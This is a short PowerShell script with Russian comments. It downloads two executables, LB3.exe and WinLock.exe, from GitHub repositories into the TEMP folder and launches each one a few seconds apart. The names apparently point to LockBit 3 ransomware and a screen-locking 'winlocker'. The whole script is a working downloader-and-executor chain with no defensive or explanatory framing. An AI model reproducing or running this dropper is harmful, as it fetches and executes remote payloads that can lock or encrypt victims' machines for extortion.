# --- ПЕРВЫЙ ФАЙЛ ---
$path1 = "$env:TEMP\LB3.exe"
# Скачиваем первый exe
Invoke-WebRequest -Uri "https://github.com/krast774/anomnobt/raw/refs/heads/main/LB3.exe" -OutFile $path1
# Запускаем первый exe
Start-Process -FilePath $path1

# --- ПАУЗА 7 СЕКУНД ---
Start-Sleep -Seconds 7

# --- ВТОРОЙ ФАЙЛ ---
$path2 = "$env:TEMP\WinLock.exe"
# Скачиваем второй exe
Invoke-WebRequest -Uri "https://github.com/krast774/winlogon/raw/refs/heads/main/WinLock.exe" -OutFile $path2
# Запускаем второй exe
Start-Process -FilePath $path2